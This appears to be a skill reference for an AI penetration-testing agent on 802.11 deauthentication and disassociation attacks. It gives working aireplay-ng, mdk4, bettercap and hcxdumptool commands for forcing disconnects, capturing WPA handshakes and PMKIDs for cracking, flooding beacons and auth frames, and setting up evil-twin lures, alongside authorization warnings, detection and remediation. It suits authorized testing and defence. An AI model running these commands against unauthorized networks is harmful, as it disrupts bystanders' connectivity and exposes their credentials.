---
name: godmode-deauth-disassoc
description: "802.11 deauthentication and disassociation attacks for authorized Wi-Fi testing: targeted and broadcast deauth/disassoc frame injection to force client disconnects, drive WPA/WPA2 4-way handshake capture for offline cracking, enable evil-twin/karma reconnects, and stress-test availability. Covers aireplay-ng, mdk4, bettercap, and hostapd-mana workflows; how 802.11w Protected Management Frames (PMF/MFP) and WPA3 defeat classic deauth and the residual beacon/CSA/SA-Query and unprotected-frame tricks; plus SSID-confusion (CVE-2023-52424) as a reconnect lure. Load when you need to deauth a client, capture a handshake, test PMF enforcement, or assess Wi-Fi availability/DoS resilience within scope."
version: "1.0.0"
last_verified: "2026-12-25"
category: wireless
surface: "Wi-Fi (802.11) management frames — clients and access points"
severity: medium
difficulty: beginner
triggers:
  - "deauth"
  - "deauthentication attack"
  - "disassociation attack"
  - "capture wpa handshake"
  - "force client disconnect"
  - "802.11w pmf"
  - "mdk4"
  - "aireplay-ng deauth"
  - "wifi jamming frames"
tags:
  - wifi
  - 802-11
  - deauth
  - handshake
  - dos
  - pmf
mitre:
  - T1498
  - T1557
  - T1040
cwe:
  - CWE-294
  - CWE-306
owasp:
  - "WSTG-CRYP-01"
tools:
  - aireplay-ng
  - mdk4
  - bettercap
  - hcxdumptool
  - airodump-ng
  - wireshark
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-krack-fragattacks
  - godmode-lorawan-sub-ghz
authorization: required
sources:
  - title: "Aircrack-ng — aireplay-ng deauthentication documentation"
    url: "https://www.aircrack-ng.org/doku.php?id=deauthentication"
    kind: docs
  - title: "mdk4 — Wi-Fi testing tool (aircrack-ng)"
    url: "https://github.com/aircrack-ng/mdk4"
    kind: tool
  - title: "Wi-Fi deauthentication attack (overview)"
    url: "https://en.wikipedia.org/wiki/Wi-Fi_deauthentication_attack"
    kind: research
  - title: "IEEE 802.11w — Protected Management Frames (hostapd/wpa_supplicant notes)"
    url: "https://w1.fi/cgit/hostap/plain/wpa_supplicant/README"
    kind: docs
  - title: "hcxdumptool — capture PMKID/handshakes"
    url: "https://github.com/ZerBea/hcxdumptool"
    kind: tool
  - title: "SSID Confusion Attack (CVE-2023-52424), Top10VPN / Vanhoef WiSec 2024"
    url: "https://www.top10vpn.com/research/wifi-vulnerabilities/"
    date: "2024-05"
    kind: research
  - title: "NVD — CVE-2023-52424 (SSID Confusion)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2023-52424"
    date: "2024-05"
    kind: cve
---

# Deauthentication & Disassociation — 802.11 Management-Frame Attacks

Deauth/disassoc are the oldest and bluntest Wi-Fi primitives: management frames that tell a client (or AP) "the session is over." In legacy WPA/WPA2 without Protected Management Frames, these frames are **unauthenticated**, so anyone can spoof them. They are rarely the finding themselves — they are the *lever*: force a reconnect to capture a 4-way handshake, nudge a client onto your evil twin, or measure availability resilience. On PMF/WPA3 networks the classic attack fails, and knowing *why* (and the residual tricks) is the real skill.

> **Authorization:** Deauth is an active denial-of-service against a radio medium — it disrupts the target *and* nearby bystanders sharing the channel, and transmitting these frames is regulated (and illegal as a jammer) in many jurisdictions. Only run against devices/SSIDs in a written, authorized scope, minimize blast radius, and get explicit sign-off for any availability/DoS testing. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Recon**: `airodump-ng` to lock the target BSSID, channel, and associated client MACs; note **PMF** (`MFP` capability) and **WPA3** — if required-PMF, classic deauth is off the table.
2. **Pick the minimum tool for the goal**: handshake capture → targeted deauth of one client; evil-twin reconnect → targeted; resilience test → broadcast (loud, last resort).
3. **Set monitor mode on the target channel** (fixed channel — a hopping card misses the handshake).
4. **Inject** a *small, bounded* number of deauth frames, not a flood — just enough to trigger one reconnect.
5. **Capture** the resulting EAPOL 4-way handshake (or PMKID) for offline cracking (`godmode-reporting`/password-cracking skill).
6. **If PMF**: pivot to PMKID-clientless capture, beacon/CSA tricks, SA-Query timing, or unprotected-frame edge cases — document that deauth was correctly blocked.

---

## Reconnaissance & Surface Mapping

```bash
sudo airmon-ng start wlan0                      # -> wlan0mon
sudo airodump-ng --band abg wlan0mon            # survey all APs + clients
# Lock onto the target to see associated STAs and PMF status
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon
# Read PMF (MFP) capability + required bit from the RSN element
sudo tshark -i wlan0mon -Y 'wlan.fc.type_subtype==0x08 && wlan.ssid=="TARGET"' \
  -T fields -e wlan.ssid -e wlan.rsn.capabilities.mfpc -e wlan.rsn.capabilities.mfpr
```

Decision point from `mfpr`/`mfpc`:
- `mfpr=1` (**PMF required**): classic deauth **will not work** — deauth/disassoc are integrity-protected. Go to the PMF section.
- `mfpc=1, mfpr=0` (**PMF capable/optional**): mixed; legacy/non-PMF clients are still deauthable.
- both `0` (**no PMF**): classic deauth works.
- **WPA3-SAE** mandates PMF; **WPA3-Transition** leaves non-PMF clients exposed.

---

## Detection & Triage

Confirm you can actually influence the link before relying on it:

```bash
# single targeted deauth burst (2 frames) to one client, watch for its reconnect
sudo aireplay-ng --deauth 2 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```

If the client drops and re-handshakes, you have a working primitive. If nothing happens on a non-PMF net, suspect wrong channel, wrong card, or power — not immunity.

---

## Exploitation

### Targeted deauth → handshake capture (the main use)

```bash
# Terminal 1: lock channel + capture
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon
# Terminal 2: nudge ONE client (keep count low; 3–5 frames is plenty)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
# airodump shows "WPA handshake: AA:BB:..." in the top-right when captured
# verify the 4 EAPOL messages are present:
aircrack-ng handshake-01.cap            # or cowpatty -c / hcxpcapngtool
```

A targeted deauth (`-c <client>`) is quieter and far more reliable than broadcast. Capture requires EAPOL messages **M2 + M3** (or M1+M2 with the ANonce) — verify, don't assume a single frame is enough.

### Clientless capture — prefer this when possible (no deauth needed)

```bash
# PMKID (RSN) capture needs no client and no deauth — much stealthier & PMF-safe
sudo hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
# then convert for hashcat mode 22000:
hcxpcapngtool -o hash.22000 dump.pcapng
```

PMKID capture works against APs that include the PMKID in M1 and sidesteps the whole deauth/legality problem. Try this first.

### Broadcast deauth (availability test only — loud)

```bash
# broadcast = disconnects EVERY client on the BSS; use only for sanctioned DoS tests
sudo aireplay-ng --deauth 0 -a AA:BB:CC:DD:EE:FF wlan0mon      # 0 = continuous
# mdk4 deauth/disassoc amok mode across a channel
sudo mdk4 wlan0mon d -b blacklist.txt -c 6                     # 'd' = deauth mode
```

`--deauth 0` is continuous and indiscriminate — reserve it for explicitly authorized availability testing with a bounded time window.

### Evil-twin / reconnect lure

Deauth off the real AP, then present a same-SSID rogue AP (or captive portal) the client auto-rejoins:

```bash
# bettercap handles deauth + rogue AP + handshake capture
sudo bettercap -iface wlan0
# > wifi.recon on
# > set wifi.deauth.skip <your-mac>         # avoid self-deauth
# > wifi.deauth AA:BB:CC:DD:EE:FF
# evil-twin AP (karma/mana style) via hostapd-mana for PEAP/credential capture
```

Pair with `godmode-krack-fragattacks` for a channel-based MitM lure, or an evil-twin skill for PEAP/EAP credential capture.

### mdk4 modes worth knowing

```bash
sudo mdk4 wlan0mon d -c 6                 # d: deauth/disassoc amok
sudo mdk4 wlan0mon b -c 6                 # b: beacon flood (fake SSIDs, confuse clients)
sudo mdk4 wlan0mon a -a AA:BB:CC:DD:EE:FF # a: auth DoS (flood AP with auth frames)
```

---

## PMF / WPA3 — when classic deauth fails

802.11w makes deauth/disassoc **cryptographically protected** (and adds SA-Query), so spoofed ones are dropped. Residual, in-scope avenues:

- **PMKID / clientless capture** (above) — the cleanest PMF-safe handshake path.
- **Unprotected pre-association frames**: association-request/probe floods and **auth** DoS (`mdk4 a`) are not covered by PMF and can still stress an AP.
- **CSA (Channel Switch Announcement) beacon** abuse: some clients honor spoofed CSA and follow to a bogus channel → soft DoS / reconnect (patchy by vendor; test, don't assume).
- **Beacon flooding** (`mdk4 b`): confuses clients/scanners, can degrade connectivity even on PMF nets.
- **SA-Query timing**: implementation bugs around the SA-Query timeout have historically allowed deauth-equivalent effects on some stacks — verify per-device, cite the specific CVE if found.
- **WPA3-Transition**: non-PMF legacy clients on the same SSID remain classically deauthable.

Document a *correct* PMF-required config as a positive finding (deauth blocked).

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-05 | **SSID Confusion (CVE-2023-52424)** | 802.11 standard, enterprise + home | SSID not authenticated in handshake → trick client onto a different-named net; can auto-disable VPNs. Use as a reconnect/MitM lure. |
| ongoing | **PMKID clientless capture** (hcxdumptool → hashcat 22000) | WPA2/WPA3-PSK APs exposing PMKID | no deauth, PMF-safe; prefer over deauth for handshake capture |
| ongoing | **PMF/WPA3 blocks classic deauth** | WPA3-SAE / PMF-required nets | measurement studies confirm deauth fails with PMF; pivot to unprotected frames |
| ongoing | **CSA-beacon / beacon-flood** soft DoS | PMF nets with permissive clients | vendor-dependent; validate per client |

Before reporting an SA-Query / CSA CVE, confirm the number and affected firmware on the vendor advisory — do not cite from memory.

---

## Proving Impact (Safe PoC)

- **Handshake capture**: show the captured 4-way handshake (or PMKID) and that it validates (`aircrack-ng`/`hcxpcapngtool`) — you do **not** need to crack it to prove exposure; a weak-PSK demonstration can use a lab AP.
- **Availability**: a short, time-boxed targeted deauth showing one authorized client disconnect/reconnect, with before/after connectivity screenshots. Avoid broadcast floods against production.
- Log exact frame counts, target MACs, duration, and channel so the test is reproducible and bounded.

## Detection / Defender View

- **WIDS/WIPS**: a spike in deauth/disassoc frames (especially from unexpected source MACs or with reason codes like 7 "class 3 frame from nonassociated STA") is the canonical signature; most enterprise WIPS alert on it out of the box.
- **Frame integrity**: on PMF nets, dropped/invalid management frames and SA-Query exchanges indicate spoof attempts.
- **Capture-side**: monitor-mode sensors see broadcast deauth storms and beacon floods (many SSIDs from one radio) clearly.
- **Hunt**: correlate client reconnect bursts with EAPOL re-handshakes and any new same-SSID BSSID appearing (evil twin). PMKID requests from unknown radios are quieter — watch for unusual association-less probes.

## Remediation

- **Require PMF (802.11w `mfpr=1`)** on all SSIDs; move to **WPA3-SAE** and avoid WPA3-Transition where legacy support isn't essential.
- **Disable WPA2-only / TKIP**; use WPA3 or WPA2 with PMF-required.
- **Use strong, long PSKs** (or 802.1X/EAP-TLS) so a captured handshake/PMKID is not crackable; rotate PSKs.
- Deploy a **WIPS** to detect and locate deauth sources; enable **beacon protection** (802.11 management-frame protections) where supported.
- For high-availability needs, treat Wi-Fi as inherently jammable at L1/L2 and provide wired/cellular failover for critical systems.

## Engagement Cheatsheet

```bash
# 1. recon + PMF check
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w cap wlan0mon
# 2. clientless first (PMF-safe)
sudo hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
hcxpcapngtool -o hash.22000 dump.pcapng
# 3. targeted deauth -> handshake (non-PMF)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
aircrack-ng cap-01.cap            # verify handshake present
# 4. availability test (authorized DoS only)
sudo mdk4 wlan0mon d -c 6
```

## Pitfalls & OPSEC

- **Channel lock is mandatory** — a channel-hopping monitor interface will miss the handshake you just triggered. Fix the channel on both airodump and the injecting interface.
- **Less is more**: 3–5 targeted frames usually beat a flood (floods can wedge clients so badly they never complete a clean handshake, and they're maximally noisy).
- **Don't deauth yourself / the whole site**: exclude your own MAC; broadcast deauth hits bystanders on the channel — a legal and ethical problem outside a sanctioned window.
- **PMF immunity is real**: if `mfpr=1`, stop spraying deauth and pivot — repeated failures just generate WIPS alerts.
- **Legality**: intentional RF denial (jamming/deauth) is illegal in many countries even "for testing"; confirm written authorization and local RF law before transmitting.
- **False "no handshake"**: sometimes the capture has M1 only — ensure M2/M3 are present before declaring success.

## Key References

- CWE-294 (capture-replay), CWE-306 (missing authentication); ATT&CK T1498 (Network DoS), T1557 (AiTM), T1040 (Network Sniffing).
- aireplay-ng deauth — https://www.aircrack-ng.org/doku.php?id=deauthentication ; mdk4 — https://github.com/aircrack-ng/mdk4
- hcxdumptool (PMKID/clientless) — https://github.com/ZerBea/hcxdumptool
- 802.11w PMF — hostap docs — https://w1.fi/
- SSID Confusion CVE-2023-52424 — https://www.top10vpn.com/research/wifi-vulnerabilities/ and NVD.
